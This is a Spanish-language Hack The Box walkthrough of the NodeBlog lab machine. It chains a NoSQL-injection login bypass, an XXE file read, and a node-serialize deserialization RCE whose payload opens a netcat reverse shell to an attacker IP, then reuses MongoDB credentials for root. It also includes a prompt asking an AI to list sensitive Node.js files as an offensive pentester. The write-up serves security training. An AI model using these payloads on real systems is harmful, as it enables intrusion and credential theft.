---
slug: nodeblog
name: NodeBlog
htb_id: yyy
os: Linux
difficulty: easy
release_date: 2026-12-16
summary: >
  NodeBlog es una máquina Linux fácil con una aplicación Node.js/Express en el puerto 5000. El acceso inicial combina un bypass de autenticación mediante NoSQL injection, una XXE para leer server.js y una deserialización insegura de la cookie auth con node-serialize para obtener RCE. La escalada reutiliza credenciales de MongoDB para sudo y root.
cves: [CVE-2017-5941]
tags:
  tech:    [nodejs, express, mongodb, xml]
  vuln:    [nosql-injection, xxe, deserialization, rce]
  recon:   [manual-recon, port-recon, service-enum, web-enum, directory-fuzzing, header-analysis]
  tools:   [nmap, ffuf, whatweb, curl, burpsuite, foxyproxy, netcat, node, mongo]
  privesc: [sudo, credential-reuse]
  post:    [tty-shell, flag-read]
---

# NodeBlog

## Resumen

| Campo | Valor |
|---|---|
| **Plataforma** | Hack The Box |
| **Sistema Operativo** | Linux |
| **Dificultad** | Easy |
| **Vector de Acceso Inicial** | NoSQL injection en el login → XXE en la subida de XML → deserialización insegura de la cookie `auth` con `node-serialize` → RCE |
| **Credenciales Obtenidas** | Credenciales de MongoDB extraídas de `db.users`; reutilizadas para `sudo` |
| **Escalada de Privilegios** | Reutilización de la contraseña de MongoDB con `sudo su` |
| **Impacto** | RCE como usuario de la aplicación, lectura arbitraria de archivos, acceso a MongoDB y root |
| **Herramientas Clave** | `nmap`, `ffuf`, `whatweb`, `curl`, Burp Suite, FoxyProxy, `node`, `netcat`, `mongo`/`mongosh` |


NodeBlog es una máquina Linux que expone una aplicación web Node.js/Express en el puerto 5000, respaldada por MongoDB.

Durante la enumeración identificamos el servicio Express y, gracias al fuzzing de directorios, localizamos las secciones de login y articles. Al sospechar el uso de MongoDB, probamos una **NoSQL injection** con operadores como `$ne` sobre el panel de login; manipulando la cabecera `Content-Type` a `application/json` logramos bypasear la autenticación y obtener una cookie `auth` válida.

Con la sesión iniciada accedemos a funcionalidades extra, entre ellas la subida de archivos XML. Al probar el procesamiento de XML con entidades externas, conseguimos explotar una **XXE** para leer archivos internos del servidor. A través de esta lectura arbitraria obtenemos `/opt/blog/server.js`, donde descubrimos que la cookie `auth` se deserializa con `node-serialize`. Aprovechando la deserialización insegura de funciones (`_$$ND_FUNC$$_` + IIFE) conseguimos **RCE** y una reverse shell como el usuario de la aplicación.

Para escalar privilegios, accedemos a la instancia local de MongoDB, enumeramos la base de datos `blog` y extraemos las credenciales de `db.users`. Después comprobamos que la contraseña también se reutiliza para la cuenta local con la que ejecutamos `sudo`, lo que nos permite convertirnos en **root** mediante `sudo su`.


## Reconocimiento

Inicialmente realizamos un escaneo con `nmap` para identificar los puertos abiertos:

```shell
echo [IP] > IP
export IP_TARGET=$(cat IP)
nmap -sS -n -Pn -vvv -p- --min-rate 5000 -oA scanTcpAllPorts $IP_TARGET
```

Los parámetros utilizados son:

- `-sS`: realiza un escaneo TCP SYN. No completa el three-way handshake de TCP.
- `-n`: no realiza resolución DNS inversa.
- `-Pn`: omite el host discovery y trata al objetivo como si estuviera activo.
- `-vvv`: muestra información más detallada durante el escaneo.
- `-p-`: escanea todos los puertos TCP, del 1 al 65535.
- `--min-rate 5000`: intenta mantener una tasa de envío de al menos 5000 paquetes por segundo.
- `-oA`: guarda los resultados en los formatos normal, XML y grepable.

![scanTcpAllPorts](../assets/scanTcpAllPorts.svg)

A continuación, realizamos un segundo escaneo para identificar los servicios y obtener información sobre sus versiones:

```bash
nmap -sCV -p22,5000 -oA scanTcpVersionPorts $IP_TARGET
```

- `-sV`: intenta detectar las versiones de los servicios.
- `-sC`: ejecuta los scripts NSE de la categoría `default`.
- `-oA`: guarda la salida en los tres formatos disponibles.

![scanTcpVersionPorts](../assets/scanTcpVersionPorts.svg)

### Interpretación del escaneo

| Puerto | Servicio Identificado | Resultado de Nmap | ¿Versión exacta? |
|-|-|-|-|
| 22 | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 | Sí |
| 5000 | HTTP | Node.js (Express middleware) | No |

El escaneo nos indica que estamos ante una aplicación web en el puerto 5000 que corre utilizando el framework minimalista Express (Express.js).

Para confirmar el resultado podemos usar la herramienta `whatweb`, que viene en Kali por defecto, o `curl` mediante una petición solo de cabeceras de respuesta.

```bash
whatweb http://$IP_TARGET:5000/
curl -kIs "http://$IP_TARGET:5000/"
```

![whatweb-out](../assets/whatweb-p5000.svg)

![curl-headers](../assets/curl-headers.svg)

> Los resultados apuntan al uso de Express. Esto nos permite considerar **MongoDB** como una posible tecnología del backend, ya que ambas suelen utilizarse juntas; sin embargo, todavía es una hipótesis que debemos comprobar durante la enumeración.

En la web podemos notar que hay una sección de login y otra de articles; sin embargo, no contamos con credenciales. Antes de intentar bypasear el login, realizamos fuzzing sobre los directorios `/` y `/articles`.

![web-1](../assets/web-1.png)

```bash
ffuf -ic -c -w '/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt' -u "http://$IP_TARGET:5000/FUZZ"
ffuf -ic -c -w '/usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt' -u "http://$IP_TARGET:5000/articles/FUZZ"
```

También buscamos archivos ocultos usando `.FUZZ`, con la finalidad de encontrar archivos como `.git`, `.bak`, etc. No hallamos resultados relevantes, así que el siguiente paso es probar un posible bypass del login mediante SQL injection o NoSQL injection.

## Bypass de autenticación (NoSQLi)

Como el escaneo identificó Express, consideramos MongoDB como una posible tecnología del backend y decidimos probar una NoSQL injection.

Para este caso, en el que tratamos de bypasear el login, vamos a utilizar inyección de operadores [1] (usando `$ne`, `$gt`, `$regex`, `$in`, etc.).

### Configuración de Burp Suite (opcional)

Para interceptar y modificar la petición de login necesitamos Burp Suite Community (o Professional) y la extensión FoxyProxy para el navegador. Veamos cómo configurarlos.

1. En FoxyProxy creamos un perfil y configuramos los campos `Title`, `Hostname` y `Port` (por ejemplo, `127.0.0.1` y `8080`). Guardamos los cambios (`Save`).

![FoxyProxy-create-perfil](../assets/FoxyProxy.png)

2. Seleccionamos el perfil que acabamos de crear (en mi caso, con el nombre **BurpSuite**).

![foxiproxy-select-perfil](../assets/foxy-proxy-created.png)

3. En Burp Suite, abrimos la pestaña `HTTP history` y seleccionamos la petición que deseamos manipular.

![first-capture](../assets/BurpFirstCap.png)

4. En el panel inferior podemos ver la petición HTTP y la respuesta del servidor. Hacemos clic derecho sobre la petición enviada por nuestro navegador y seleccionamos `Send to Repeater`, o pulsamos `Ctrl+R`.

5. En la pestaña `Repeater` podemos modificar la petición HTTP y enviarla nuevamente al servidor.

![repeater-section](../assets/repeater-section.png)

Con esto ya podemos interceptar y manipular las peticiones HTTP desde Burp Suite.

Para **continuar**, capturamos la petición de login con Burp Suite y modificamos la cabecera `Content-Type`, estableciendo su valor en `application/json` para indicar que el cuerpo de la petición está codificado en JSON.

![headers-init](../assets/Burp-change-1.png)

```js
{"user": {"$ne":""}, "password": {"$ne": ""}}
```

![change-headers-json](../assets/Burp-json-send.png)

Aquí indicamos que el campo `user` no debe ser igual (`$ne`) a `""` y que el campo `password` tampoco debe serlo. El middleware de JSON de Express interpreta el cuerpo de la petición y entrega el objeto resultante al código de la aplicación. Después, la aplicación utiliza esos valores para construir la consulta que envía a MongoDB, donde se interpretan los operadores como `$ne`. El resultado concreto depende de cómo esté implementada esa consulta en el servidor.

También podríamos probar otros operadores que permitan construir condiciones válidas para eludir la autenticación, dependiendo de la lógica de la aplicación.

> Nota:
> - `$ne` → not equal (no es igual)
> - `$gt` → greater than (mayor que)
> - `$regex` → regular expression (coincide con una expresión regular)
> - `$in` → in (pertenece a)

> Nota:
> Ten en cuenta que las NoSQL injection también se pueden realizar utilizando arrays, no solo JSON. Por ejemplo: `user[$ne]=fox&password[$ne]=fox` [2].
> Al igual que con JSON, podemos utilizar los operadores.

Podemos notar que las respuestas de ambas imágenes son diferentes. La variación de `Content-Length` puede servir como una señal auxiliar, aunque no es una prueba concluyente por sí sola. Lo importante es comprobar el cambio en la respuesta y, especialmente, la presencia de `Set-Cookie` con la cookie `auth`. Como el segundo intento ha permitido bypasear el login, copiamos esa cookie y la agregamos en nuestro navegador.

Al recargar la web obtenemos nuevas funciones, como subir un archivo, crear un nuevo artículo, etc.

![web-admin](../assets/web-admin-1.png)

## Subida de archivos y XXE

En este punto podríamos probar XSS al crear un nuevo artículo, pero no parece un vector útil en este escenario porque no identificamos a otro usuario que vaya a visualizar el contenido. Otra opción es probar la funcionalidad de subida de archivos utilizando la opción `UPLOAD` con un archivo no válido. Al intentar subir un archivo con una extensión cualquiera, la respuesta es:

![xxe-1](../assets/xxe-web-1.png)

Como vemos en la respuesta, solo nos permite subir archivos XML y con una estructura definida.

Subimos el siguiente contenido:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<post>
	<title>testing</title>
	<description>test description</description>
	<markdown>test md</markdown>
</post>
```

![xxe-2](../assets/xxe-web-2.png)

La respuesta indica que las etiquetas enviadas se reflejan en la web. Esta observación confirma que la aplicación procesa el contenido XML, pero por sí sola no demuestra que exista una XXE. Para comprobarlo, creamos un XML que declare una entidad externa e intentamos que el parser la resuelva para leer un archivo interno [4].

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY file SYSTEM "file:///etc/passwd">]>
<post>
	<title>testing</title>
	<description>test description</description>
	<markdown>&file;</markdown>
</post>
```

![xxe-3](../assets/xxe-web-3.png)

Conseguimos lectura arbitraria de archivos mediante XXE (no es un LFI clásico, aunque el impacto pueda ser similar). Ahora podemos buscar archivos que contengan información sensible teniendo en cuenta las tecnologías que enumeramos al inicio (Express y Node.js). Para obtener más contexto, también podemos provocar un error durante la autenticación y comprobar si la respuesta revela información sobre la aplicación.

![xxe-4](../assets/xxe-web-4.png)

Notamos que la web está montada en el directorio `/opt/blog`; entonces probemos leer archivos tomando en cuenta este directorio.

```txt
config.json
secret.json
app.js
index.js
server.js
```

Puedes buscar listas de archivos sensibles en tu buscador favorito o pedirle a la AI que genere una lista de archivos.

```txt
Actúa como un investigador de seguridad ofensiva y pentester senior especializado en entornos Node.js y Express desplegados en servidores Linux (como /var/www/...).

Necesito una lista exhaustiva y sin resúmenes superficiales de TODOS los archivos, carpetas, artefactos y paquetes sensibles o explotables que suelen existir dentro del directorio de una aplicación Node.js/Express en producción o desarrollo.

Organiza tu respuesta en las siguientes categorías detalladas:
1. Archivos de configuración, secretos, tokens y variables de entorno (incluyendo variantes ocultas o de respaldo).
2. Paquetes críticos dentro de `node_modules/` cuyo solo presencia revela vectores de ataque graves (ej. `node-serialize`, `vm2`, librerías vulnerables a Prototype Pollution, SSTI, RCE, Path Traversal, etc.) indicando brevemente el vector de cada uno.
3. Archivos de estado, sesiones en disco, volcados de memoria (heapdumps), cachés y temporales generados por middlewares de Express.
4. Artefactos de compilación, transpilación, debugging y source maps (TypeScript, Webpack, Vite, V8).
5. Archivos de infraestructura, gestores de procesos, contenedores y CI/CD (PM2, Docker, GitHub Actions, Nginx, etc.).
6. Estructura interna propia de Express, motores de plantillas, ORMs y archivos residuales de editores o control de versiones (`.git`, `.npmrc`, etc.).

Para cada elemento de la lista indica:
- Ruta o nombre exacto del archivo/carpeta.
- Qué información crítica contiene o por qué es peligroso si se filtra o se lee mediante Path Traversal / LFI / mala configuración de `express.static`.

No omitas ejemplos reales ni te limites a lo obvio; quiero una guía de referencia completa a nivel profesional.
```

El archivo que lograremos leer es `server.js` en `/opt/blog/server.js`.

![xxe-5](../assets/xxe-web-5.png)

## Análisis de código

### Deserialización insegura en node-serialize

En el archivo `server.js` vemos que se usa `node-serialize` para deserializar la cookie, como vemos en el siguiente código.

![serialize-1](../assets/serialize-web-1.png)

1. El script carga el módulo `require('node-serialize')`.
2. La función `authenticated` deserializa el parámetro `c` utilizando la función `serialize.unserialize`.
3. Esta función es llamada cuando se ejecuta la siguiente línea `app.get` en el directorio raíz (`/`).
4. La función `authenticated` es renderizada y recibe como argumento `req.cookies.auth`, es decir, la cookie que tiene como clave `auth`.
5. Nosotros tenemos control sobre el valor de la cookie.
6. Según [5] y [6], podemos obtener ejecución remota de código (RCE) porque esta versión de `node-serialize` reconstruye las funciones serializadas identificadas con el prefijo `_$$ND_FUNC$$_` mediante evaluación dinámica.
7. Finalmente construimos el JSON con el prefijo `_$$ND_FUNC$$_` y añadimos `()` al final para invocar la función durante el proceso de deserialización. Después, codificamos el valor para la cookie (URL encoding) y lo agregamos al navegador. Cuando el servidor deserializa la cookie, la función se ejecuta.

Ahora ejecutemos la idea. Primero veamos cómo es la estructura de la cookie.

![serialize-2](../assets/serialize-web-2.png)

Decodificamos y queda así:

```json
{"user":{"$ne":""},"sign":"4b7029c2a4ed7527255315fc356bf082"}
```

Entonces, vamos a crear nuestro payload según el paso 7 y utilizando el siguiente script [5].

```js
var y = {rce: function () {require("child_process").exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.109 1234 >/tmp/f")}}

var serialize = require("node-serialize")
var payload_serialized = serialize.serialize(y)
console.log("Serialized: \n" + payload_serialized)
```

> Recuerda reemplazar `10.10.14.109` por tu IP de atacante.

Ejecutamos con el comando `node serializePayload.js` y nos responde con:

```txt
Serialized: 
{"rce":"_$$ND_FUNC$$_function () {require(\"child_process\").exec(\"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.109 1234 >/tmp/f\")}"}
```

A esto le agregamos `()` al final de la función para invocarla como una expresión de función ejecutada inmediatamente (IIFE) durante la evaluación dinámica (eval) que realiza la biblioteca. Entonces nos queda así:

```json
{"rce":"_$$ND_FUNC$$_function () {require(\"child_process\").exec(\"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.109 1234 >/tmp/f\")}()"}
```

URL-encodeamos y agregamos al navegador.

![serialize-3](../assets/serialize-web-3.png)

Nos ponemos en escucha en nuestra máquina:

```bash
nc -lvnp 1234
```

Y obtenemos una shell.

## Tratamiento de TTY

La reverse shell inicial no ofrece todas las características de una terminal interactiva. Por eso mejoramos la TTY para trabajar con mayor comodidad y disponer de funciones como el manejo adecuado de la entrada y de las señales.

1. Ejecutamos el siguiente comando en la shell que obtuvimos:

```shell
script /dev/null -c bash
```

![shell-tty-1](../assets/shell-tty-1.png)

2. Ponemos en pausa el proceso que tiene la shell utilizando `Ctrl+Z`.

![shell-tty-2](../assets/shell-tty-2.png)

3. En nuestra terminal atacante, ejecutamos el siguiente comando para desactivar el eco local, poner la terminal en modo *raw* y traer la sesión a primer plano (nota: al haber usado `Ctrl+Z`, no verás lo que escribes hasta presionar `Enter`):

```shell
stty raw -echo; fg
```

4. Una vez recuperada la sesión, reiniciamos los parámetros de la terminal definiendo el tipo `xterm` para habilitar el uso de teclas especiales y el limpiado de pantalla (`Ctrl+L`):

```shell
reset xterm
```

![shell-tty-3](../assets/shell-tty-3.png)

5. Definimos `bash` como nuestra shell por defecto exportando su variable de entorno:

```bash
export SHELL=/bin/bash
export TERM=xterm
```

![shell-tty-4](../assets/shell-tty-4.png)

6. Finalmente igualamos el tamaño de nuestra shell con la que tenemos. En nuestra terminal ejecutamos el comando `stty size` y, en base a esos valores, usamos el siguiente comando en la shell de la víctima:

```bash
stty rows 50 cols 236
```

## Obtención de la flag de usuario

Al intentar leer la flag en `/home/admin/user.txt`, nos encontramos con un error de permisos. 

1. Revisamos los permisos del directorio personal de `admin`:

```shell
ls -ld /home/admin
```

Observamos que el propietario (`admin`) no tiene asignado el permiso de ejecución (`x`), el cual es necesario en Linux para poder atravesar y acceder al contenido de un directorio.

2. Añadimos el permiso de ejecución para el propietario:

```shell
chmod u+x /home/admin
```

3. Finalmente, accedemos al directorio y leemos la flag:

```shell
cat /home/admin/user.txt
```

--- 
## Escalada de privilegios

Como ya identificamos que la aplicación utiliza MongoDB, podemos intentar conectarnos a la instancia local mediante una shell interactiva, usando `mongosh` o `mongo` si se trata de una instalación más antigua. En este caso usamos `mongo`.

Utilizando las siguientes instrucciones podemos buscar usuarios, contraseñas, secretos, API keys, etc.

```mongo
show dbs
use blog
show collections
db.users.find()
```

![privesc-1](../assets/privesc.png)

Probamos la contraseña encontrada para comprobar si también se reutiliza para la cuenta local con la que estamos ejecutando `sudo`. Recordemos que `sudo` autentica al usuario del sistema que ejecuta el comando; no valida directamente las credenciales contra MongoDB.

```bash
sudo -l
```

![privesc-2](../assets/privesc-2.png)

La salida de `sudo -l` permite comprobar qué comandos puede ejecutar nuestro usuario con privilegios elevados. En este caso, la contraseña reutilizada y los permisos disponibles nos permiten ejecutar `sudo su` y cambiar a `root`. ¡Pwned!

--- 

## Post-Explotación

Con acceso como `root`, se recomienda:

- Leer la flag de root en `/root/root.txt` y documentar la evidencia.
- Revisar usuarios, grupos y servicios activos para entender el contexto de la máquina.
- Eliminar los archivos temporales creados durante la explotación (`/tmp/f`) y cualquier XML o payload subido.
- Comprobar si existen mecanismos de persistencia o tareas programadas que pudieran verse afectados.
- Registrar las credenciales de MongoDB y su reutilización como hallazgo principal de escalada.

## Lecciones Aprendidas

- Las NoSQL injection no solo se explotan con cadenas; los operadores como `$ne`, `$gt`, `$regex` o `$in` pueden permitir un bypass de autenticación cuando la aplicación incorpora datos controlados por el usuario en consultas a MongoDB sin validarlos adecuadamente.
- Una funcionalidad de subida de XML debe deshabilitar entidades externas; una XXE puede derivar en lectura arbitraria de archivos.
- `node-serialize` es peligroso si se usa `unserialize` sobre datos controlados por el usuario: las funciones serializadas con `_$$ND_FUNC$$_` pueden ejecutarse mediante `eval`.
- La reutilización de credenciales de MongoDB para `sudo` demuestra la importancia de no compartir contraseñas entre servicios.
- El tratamiento de TTY es clave para trabajar cómodamente tras una reverse shell.

--- 

## Referencias

[1] [NoSQL injection](https://hacktricks.wiki/es/pentesting-web/nosql-injection.html?highlight=nosql#nosql-injection)
[2] [NoSQL injection list](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/NoSQL%20Injection)
[3] [Getting rid of pre and post conditions in NoSQL injections](https://sensepost.com/blog/2025/getting-rid-of-pre-and-post-conditions-in-nosql-injections/)
[4] [XXE](https://hacktricks.wiki/es/pentesting-web/xxe-xee-xml-external-entity.html?highlight=xml#xxe---xee---entidad-externa-xml)
[5] [node-serialize](https://hacktricks.wiki/es/pentesting-web/deserialization/index.html?highlight=deserializ#node-serialize)
[6] [Exploiting Node.js deserialization bug for Remote Code Execution](https://opsecx.com/blog/exploiting-node-js-deserialization-bug-for-remote-code-execution)
[7] [NoSQL Injection](https://portswigger.net/web-security/nosql-injection)
[pentest-monkey](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
